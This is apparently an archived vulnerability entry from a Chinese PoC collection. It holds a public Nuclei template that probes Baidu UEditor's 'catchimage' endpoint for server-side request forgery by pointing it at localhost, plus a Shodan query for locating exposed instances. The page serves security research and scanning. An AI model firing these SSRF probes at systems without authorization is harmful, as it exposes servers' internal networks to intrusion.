---
title: 'ueditor-ssrf: UEditor - Server Side Request Forgery'
cve: ''
severity: 中危
type: ''
vendor: baidu
product: ueditor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ueditor/ueditor-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/r5UJh3h6mh15JuYMm2igZlnvLETqt8CfeH5G_GfmFE4Sf0IDmKYAwklI1UCbV5Qp4olEkt2s1dsLFHrSudp0ncu3frs0rtk
references:
- https://www.sentinelone.com/vulnerability-database/cve-2026-3026/
- https://s4e.io/tools/ueditor-server-side-request-forgery
- https://www.vulncheck.com/advisories/doracms-ueditor-remote-image-fetch-ssrf
- https://github.com/advisories/GHSA-cvpq-jx4g-whh2
- https://nvd.nist.gov/vuln/detail/CVE-2026-3026
- https://github.com/doramart/DoraCMS/issues/268
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/others/Ueditor-%E7%BC%96%E8%BE%91%E5%99%A8%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%93.md
- https://cloud.tencent.com/developer/news/221845
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ueditor/ueditor-ssrf.yaml
- https://vuldb.com/submit/756522
---

# ueditor-ssrf: UEditor - Server Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/r5UJh3h6mh15JuYMm2igZlnvLETqt8CfeH5G_GfmFE4Sf0IDmKYAwklI1UCbV5Qp4olEkt2s1dsLFHrSudp0ncu3frs0rtk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ueditor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

UEditor contains an Server Side Request Forgery vulnerability.

## PoC

```yaml
id: ueditor-ssrf

info:
  name: UEditor - Server Side Request Forgery
  author: pwnhxl
  severity: medium
  description: UEditor contains an Server Side Request Forgery vulnerability.
  reference:
    - https://xz.aliyun.com/t/4154
    - https://www.seebug.org/vuldb/ssvid-97311
  classification:
    cpe: cpe:2.3:a:baidu:ueditor:*:*:*:*:*:*:*:*
    cwe-id: CWE-99,CWE-918
  metadata:
    verified: true
    max-request: 2
    vendor: baidu
    product: ueditor
    shodan-query: html:"UEditor"
  tags: ueditor,ssrf,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/ueditor/php/controller.php?action=catchimage&source[]=http://127.0.0.1:{{rand_text_numeric(6)}}/?1.png"
      - "{{BaseURL}}/ueditor/jsp/controller.jsp?action=catchimage&source[]=http://127.0.0.1:{{rand_text_numeric(6)}}/?1.png"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '\u94fe\u63a5\u4e0d\u53ef\u7528'
          - '"original":'
          - '"SUCCESS"'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e550f2516fc479e09fd3367e8906ffc7ea4363bc24aa6dfac26fea551f8c1ec80221008804ee22af831367a156d978cd3254371e41ec2938bc02f2d85992b48a454fba:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ueditor-ssrf-ueditor-server-side-request-forgery.yaml`](../../pocs/2025/2025_ueditor-ssrf-ueditor-server-side-request-forgery.yaml)


## 参考链接

- https://www.sentinelone.com/vulnerability-database/cve-2026-3026/
- https://s4e.io/tools/ueditor-server-side-request-forgery
- https://www.vulncheck.com/advisories/doracms-ueditor-remote-image-fetch-ssrf
- https://github.com/advisories/GHSA-cvpq-jx4g-whh2
- https://nvd.nist.gov/vuln/detail/CVE-2026-3026
- https://github.com/doramart/DoraCMS/issues/268
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/others/Ueditor-%E7%BC%96%E8%BE%91%E5%99%A8%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%93.md
- https://cloud.tencent.com/developer/news/221845
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ueditor/ueditor-ssrf.yaml
- https://vuldb.com/submit/756522
